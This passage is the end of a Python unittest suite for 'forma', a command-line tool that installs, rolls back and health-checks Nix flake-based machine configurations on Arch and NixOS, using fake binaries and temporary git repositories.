        self.assertEqual(written, "sr_RS@latin")
        self.assertNotIn(self.FALLBACK, result.stdout + result.stderr)

    def test_install_refuses_an_unsupported_locale_option(self):
        for locale in ("en_US", "zz_ZZ.UTF-8", "ur_PK.UTF-8", "es_419.UTF-8"):
            with self.subTest(locale=locale):
                result, _ = self.install_locale("--locale", locale)
                self.assertEqual(result.returncode, 2, result.stderr)
                self.assertIn(
                    "select a supported UTF-8 locale such as en_US.UTF-8",
                    result.stderr,
                )
                self.assertEqual(
                    (self.flake / "configuration.nix").read_text(),
                    "# shipped example\n",
                )

    def test_install_refuses_a_supported_list_without_utf8_entries(self):
        for text in ("", "en_US ISO-8859-1\n"):
            with self.subTest(text=text):
                self.tearDown_install()
                env = self.prepare_install()
                (self.root / "machine/usr/share/i18n/SUPPORTED").write_text(text)
                result = self.run_forma("install", "--yes", **env, LANG="en_US.utf8")
                self.assertEqual(result.returncode, 2, result.stderr)
                self.assertIn(
                    "/usr/share/i18n/SUPPORTED has no UTF-8 locale", result.stderr
                )
                self.assertEqual(
                    (self.flake / "configuration.nix").read_text(),
                    "# shipped example\n",
                )

    def test_install_without_a_supported_list_keeps_lang(self):
        env = self.prepare_install()
        (self.root / "machine/usr/share/i18n/SUPPORTED").unlink()
        result = self.run_forma("install", "--yes", **env, LANG="en_US.utf8")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn(
            'lang = "en_US.UTF-8";', (self.flake / "configuration.nix").read_text()
        )
        self.assertNotIn(self.FALLBACK, result.stdout + result.stderr)

    def machine_repository(self):
        """A bare machine repository whose flake pins Forma v0.9.0."""
        work = self.root / "machine-work"
        work.mkdir()
        (work / "flake.nix").write_text(
            '{ inputs.forma.url = "github:abnertu/forma/v0.9.0"; outputs = _: { }; }\n'
        )
        (work / "flake.lock").write_text(self.lock("a" * 40, "v0.9.0"))
        (work / "configuration.nix").write_text("# restored machine\n")
        identity = ["-c", "user.name=t", "-c", "user.email=t@t"]
        for args in (["init", "-q"], ["add", "."], ["commit", "-qm", "machine"]):
            subprocess.run(["git", "-C", str(work), *identity, *args], check=True)

        bare = self.root / "machine.git"
        subprocess.run(
            ["git", "clone", "-q", "--bare", str(work), str(bare)], check=True
        )

        return str(bare)

    def test_install_from_a_repository_clones_upgrades_and_updates(self):
        env = self.prepare_install()
        machine = self.root / "restored"
        result = self.run_forma(
            "--dir",
            str(machine),
            "install",
            "--repo",
            self.machine_repository(),
            "--yes",
            **env,
        )
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertTrue((machine / ".git").is_dir())
        self.assertIn("/v0.9.0", (machine / "flake.nix").read_text())
        self.assertEqual(
            (machine / "configuration.nix").read_text(), "# restored machine\n"
        )
        self.assertEqual(len(self.updates()), 1)
        self.assertEqual(self.deploys(), ["deploy --plan", "deploy --update"])

    def test_install_from_a_repository_refuses_before_writing(self):
        env = self.prepare_install()
        repository = self.machine_repository()
        occupied = self.root / "occupied"
        occupied.mkdir()
        (occupied / "notes").write_text("keep\n")
        flakeless = self.root / "flakeless-work"
        flakeless.mkdir()
        (flakeless / "README").write_text("no flake\n")
        identity = ["-c", "user.name=t", "-c", "user.email=t@t"]
        for git_args in (["init", "-q"], ["add", "."], ["commit", "-qm", "x"]):
            subprocess.run(
                ["git", "-C", str(flakeless), *identity, *git_args], check=True
            )

        # The fake nix writes its call log there.
        self.calls.touch()
        before = sorted(p.name for p in self.root.iterdir())
        for machine, args, extra in (
            (occupied, ("--repo", repository), {}),
            (self.root / "fresh", ("--repo", str(flakeless)), {}),
            (self.root / "fresh", ("--repo", str(self.root / "absent.git")), {}),
            (self.root / "fresh", ("--repo", repository, "--role", "minimal"), {}),
            (
                self.root / "fresh",
                ("--repo", repository),
                {"FAKE_UPDATE_STATUS": "1"},
            ),
        ):
            with self.subTest(machine=machine.name, args=args, extra=sorted(extra)):
                result = self.run_forma(
                    "--dir", str(machine), "install", *args, "--yes", **(env | extra)
                )
                self.assertEqual(result.returncode, 2, result.stderr)
                self.assertEqual(self.deploys(), [])
                if machine == occupied:
                    self.assertEqual(
                        sorted(p.name for p in occupied.iterdir()), ["notes"]
                    )
                else:
                    self.assertFalse(machine.exists())

                self.assertEqual(sorted(p.name for p in self.root.iterdir()), before)

    def test_install_keeps_uncommitted_configuration(self):
        env = self.prepare_install()
        (self.flake / "configuration.nix").write_text("# local edits\n")
        result = self.run_forma("install", "--yes", **env)
        self.assertEqual(result.returncode, 2)
        self.assertIn("uncommitted", result.stderr)
        self.assertEqual(
            (self.flake / "configuration.nix").read_text(), "# local edits\n"
        )
        self.assertEqual(
            self.run_forma("install", "--yes", "--force", **env).returncode, 0
        )

    def test_install_refuses_an_untracked_configuration(self):
        env = self.prepare_install()
        git = [
            "git",
            "-C",
            str(self.flake),
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@t",
        ]
        subprocess.run([*git, "rm", "-q", "--cached", "configuration.nix"], check=True)
        subprocess.run([*git, "commit", "-qm", "untrack"], check=True)
        result = self.run_forma("install", "--yes", **env)
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("uncommitted", result.stderr)
        self.assertEqual(
            (self.flake / "configuration.nix").read_text(), "# shipped example\n"
        )

    def new_machine(self):
        """A machine flake that a first `forma install --yes` created; no commit."""
        env = self.prepare_install()
        machine = self.root / "created"
        result = self.run_forma("--dir", str(machine), "install", "--yes", **env)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.calls.unlink()

        return machine, env

    def test_install_keeps_an_edit_in_a_checkout_without_a_commit(self):
        machine, env = self.new_machine()
        (machine / "configuration.nix").write_text("# local edits\n")
        result = self.run_forma("--dir", str(machine), "install", "--yes", **env)
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("uncommitted", result.stderr)
        self.assertEqual((machine / "configuration.nix").read_text(), "# local edits\n")
        self.assertEqual(self.deploys(), [])
        result = self.run_forma(
            "--dir", str(machine), "install", "--yes", "--force", **env
        )
        self.assertEqual(result.returncode, 0, result.stderr)

    def test_install_refuses_a_configuration_that_git_ignores(self):
        machine, env = self.new_machine()
        git = ["git", "-C", str(machine)]
        subprocess.run([*git, "rm", "-q", "--cached", "configuration.nix"], check=True)
        (machine / ".gitignore").write_text("configuration.nix\n")
        result = self.run_forma(
            "--dir", str(machine), "install", "--yes", "--force", **env
        )
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("configuration.nix", result.stderr.splitlines()[-1])
        self.assertNotIn("Traceback", result.stderr)
        self.assertEqual(self.deploys(), [])

    def test_install_runs_after_an_upgrade_in_a_checkout_without_a_commit(self):
        machine, env = self.new_machine()
        args = ["--dir", str(machine), "install", "--yes"]
        result = self.run_forma(*args, "--snapshot", "2020-01-01", **env)
        self.assertEqual(result.returncode, 0, result.stderr)
        result = self.run_forma(
            "--dir", str(machine), "upgrade", "system", FORMA_ROOT=str(self.root)
        )
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertNotIn('"2020-01-01"', (machine / "configuration.nix").read_text())
        result = self.run_forma(*args, **env)
        self.assertEqual(result.returncode, 0, result.stderr)

    def test_install_runs_a_third_time_in_a_checkout_without_a_commit(self):
        machine, env = self.new_machine()
        for snapshot in ("2026-01-03", "2026-01-04"):
            result = self.run_forma(
                "--dir", str(machine), "install", "--snapshot", snapshot, "--yes", **env
            )
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertIn(
                f'arch.snapshot = "{snapshot}";',
                (machine / "configuration.nix").read_text(),
            )
            self.assertEqual(self.deploys(), ["deploy --plan", "deploy --update"])
            self.calls.unlink()

    def tearDown_install(self):
        shutil.rmtree(self.flake / ".git", ignore_errors=True)
        shutil.rmtree(self.root / "machine", ignore_errors=True)
        self.calls.unlink(missing_ok=True)

    def test_usage_errors_run_nothing(self):
        for args in (
            (),
            ("bogus",),
            ("switch", "extra"),
            ("ai", "prepare", "everything"),
            ("rollback", "latest"),
        ):
            with self.subTest(args):
                self.assertEqual(self.run_forma(*args).returncode, 2)

        self.assertEqual(self.recorded(), [])

    def nixos_machine(self):
        """A NixOS checkout: a committed Git flake, a current and a booted system."""
        git = [
            "git",
            "-C",
            str(self.flake),
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@t",
        ]
        subprocess.run([*git[:3], "init", "-q"], check=True)
        subprocess.run([*git, "add", "flake.nix"], check=True)
        subprocess.run([*git, "commit", "-qm", "init"], check=True)
        head = subprocess.run(
            [*git[:3], "rev-parse", "HEAD"], capture_output=True, text=True, check=True
        ).stdout.strip()
        (self.root / "etc").mkdir(exist_ok=True)
        (self.root / "etc/NIXOS").write_text("")
        for system in ("current-system", "booted-system"):
            (self.root / "run" / system).mkdir(parents=True)
            (self.root / "run" / system / "kernel").symlink_to(self.root / "kernel-a")

        bin_dir = self.root / "bin"
        self.script(bin_dir / "nixos-version", 'echo "${SYSTEM_REVISION:-}"')
        self.script(
            bin_dir / "systemctl",
            'case "$*" in\n'
            '  "--failed --output=json") echo "${FAILED:-[]}" ;;\n'
            '  "--user --failed --output=json") echo "[]" ;;\n'
            "  *) exit 1 ;;\n"
            "esac",
        )

        return head, {"FORMA_ROOT": str(self.root)}

    def test_nixos_rollback_sets_the_system_profile_and_switches(self):
        _, env = self.nixos_machine()
        profile = self.system_generations("system")
        self.assertEqual(self.run_forma("rollback", **env).returncode, 0)
        target = self.root / "system-5"
        calls = self.recorded()
        self.assertEqual(calls[0], f"sudo nix-env -p {profile} --set {target}")
        self.assertTrue(
            calls[1].startswith("sudo systemd-run")
            and calls[1].endswith(f"{target}/bin/switch-to-configuration switch")
        )

    def test_nixos_refuses_arch_only_commands(self):
        _, env = self.nixos_machine()
        for args in (
            ("uninstall",),
            ("forget", "file:x"),
            ("changes",),
            ("ai", "prepare"),
            ("hotspot", "prepare"),
        ):
            with self.subTest(args):
                result = self.run_forma(*args, **env)
                self.assertEqual(result.returncode, 2)
                self.assertIn(f"{args[0]} is not supported on NixOS", result.stderr)

        self.assertFalse(
            any(call.startswith(("deploy", "sudo")) for call in self.recorded())
        )

    def test_nixos_noctalia_runs_the_app(self):
        _, env = self.nixos_machine()
        for action in ("deploy", "capture"):
            with self.subTest(action):
                result = self.run_forma("noctalia", action, NIX_STATUS="3", **env)
                self.assertEqual(result.returncode, 3, result.stderr)
                self.assertIn(f"#noctalia-config -- {action} ", self.recorded()[-1])

        self.run_forma("--verbose", "noctalia", "deploy", **env)
        self.assertTrue(self.recorded()[-1].endswith(" --verbose"))

    def test_install_refuses_on_nixos(self):
        (self.root / "etc").mkdir()
        (self.root / "etc/NIXOS").write_text("")
        result = self.run_forma("install", "--yes", FORMA_ROOT=str(self.root))
        self.assertEqual(result.returncode, 2)
        self.assertIn("install is not supported on NixOS", result.stderr)
        self.assertEqual(self.recorded(), [])

    def test_nixos_packages_reads_the_current_system(self):
        _, env = self.nixos_machine()
        user = pwd.getpwuid(os.getuid()).pw_name
        rows = [
            {
                "name": "curl",
                "native": "curl",
                "manager": "nixos",
                "owner": "base",
                "kind": "required",
                "hold": False,
                "homes": [],
            },
            {
                "name": "qemu-desktop",
                "native": "qemu",
                "manager": "nixos",
                "owner": "kvm",
                "kind": "required",
                "hold": False,
                "homes": [],
            },
            {
                "name": "nix-output-monitor",
                "native": None,
                "manager": "home-manager",
                "owner": "profile-dev",
                "kind": "default",
                "hold": False,
                "homes": [user],
            },
        ]
        (self.root / "manifest.json").write_text(json.dumps(rows))
        (self.root / "run/current-system/nix-config-packages.json").write_text(
            '["curl"]'
        )
        result = self.run_forma(
            "packages", FAKE_EVAL=str(self.root / "manifest.json"), **env
        )
        self.assertEqual(result.returncode, 0, result.stderr)
        table = {
            line.split()[0]: line.split()
            for line in result.stdout.split("\n\n")[0].splitlines()[1:]
        }
        self.assertEqual(table["curl"][2:], ["NixOS", "base", "required", "installed"])
        self.assertEqual(table["qemu-desktop"][-1], "pending")
        self.assertEqual(table["nix-output-monitor"][-1], "pending")
        self.assertNotIn("Unmanaged", result.stdout)
        self.assertNotIn("Duplicates", result.stdout)

    def test_nixos_checkhealth_reports_nixos_findings(self):
        head, env = self.nixos_machine()
        self.script(
            self.root / "bin/noctalia-config",
            'echo "Noctalia preferences match the declaration"',
        )
        (self.flake / "untracked.txt").write_text("")
        result = self.run_forma("checkhealth", SYSTEM_REVISION=head, **env)
        self.assertEqual(result.returncode, 0, result.stdout)
        labels = [line.split()[1] for line in result.stdout.splitlines()]
        self.assertEqual(
            labels,
            [
                "switch",
                "kernel",
                "failed",
                "started",
                "lock",
                "keyring",
                "noctalia",
                "leftover",
                "develop",
                "guest",
            ],
        )

        (self.root / "run/booted-system/kernel").unlink()
        (self.root / "run/booted-system/kernel").symlink_to(self.root / "kernel-b")
        (self.flake / "flake.nix").write_text("{ }")
        self.script(
            self.root / "bin/noctalia-config",
            'echo "Uncaptured Noctalia changes in: bar; run forma noctalia capture"\n'
            "exit 3",
        )
        result = self.run_forma(
            "checkhealth",
            SYSTEM_REVISION="0" * 40,
            FAILED='[{"unit": "broken.service", "active": "failed"}]',
            **env,
        )
        self.assertEqual(result.returncode, 1)
        warnings = {
            line.split()[1]: line
            for line in result.stdout.splitlines()
            if line.startswith("warn")
        }
        self.assertEqual(sorted(warnings), ["failed", "kernel", "noctalia", "switch"])
        self.assertIn("Uncaptured Noctalia changes in: bar", warnings["noctalia"])
        self.assertIn("0" * 40, warnings["switch"])
        self.assertIn("uncommitted", warnings["switch"])
        self.assertIn("reboot", warnings["kernel"])

        unrecorded = self.run_forma("checkhealth", **env)
        self.assertIn("pass self to forma.lib.mkFlake", unrecorded.stdout)

    def health_terminal(self):
        """Return a function that runs checkhealth on a terminal, on a machine
        with or without a problem, and gives its lines and what follows them."""
        head, env = self.nixos_machine()
        self.script(
            self.root / "bin/noctalia-config",
            'echo "Noctalia preferences match the declaration"',
        )
        self.color_terminal()

        def run(*, problem, size=(40, 100), **changed):
            env["SYSTEM_REVISION"] = "0" * 40 if problem else head
            plain = self.run_forma("checkhealth", **env)
            self.assertEqual("warn" in plain.stdout, problem, plain.stdout)
            code, output = self.run_forma_tty(
                "checkhealth", size=size, **(env | changed)
            )
            self.assertEqual(code, int(problem))
            output = ROW.sub("", output)
            lines = "".join(
                output.splitlines(keepends=True)[: plain.stdout.count("\n")]
            )
            self.assertEqual(without_styles(lines), plain.stdout)

            return output.removeprefix(lines)

        return run

    def test_checkhealth_ends_with_the_figure_of_the_state(self):
        run = self.health_terminal()
        for colors in ({}, {"COLORTERM": "truecolor"}):
            with self.subTest(colors):
                figures = [run(problem=problem, **colors) for problem in (False, True)]
                self.assertNotEqual(*figures)
                for figure in figures:
                    self.assertTrue(figure.startswith("\n"), figure)
                    self.assertRegex(figure, "[▀▄]")
                    self.assertLessEqual(set(without_styles(figure)), set("\n ▀▄"))
                    for line in figure.splitlines():
                        self.assertTrue(last_code_resets(line), repr(line))

    def test_checkhealth_prints_no_figure_that_a_terminal_cannot_show(self):
        run = self.health_terminal()
        for name, size, changed in (
            ("16 colors", (40, 100), {"TERM": "linux"}),
            ("few rows", (10, 100), {}),
            ("few columns", (200, 10), {}),
            # Ten lines, six of the figure and three more need 19 rows, but
            # each line wraps here.
            ("wrapped lines", (22, 24), {}),
            ("no size", (0, 0), {}),
            ("NO_COLOR", (40, 100), {"NO_COLOR": ""}),
            ("CI", (40, 100), {"CI": "1"}),
            ("dumb", (40, 100), {"TERM": "dumb"}),
        ):
            with self.subTest(name):
                self.assertEqual(run(problem=False, size=size, **changed), "")


if __name__ == "__main__":
    unittest.main()
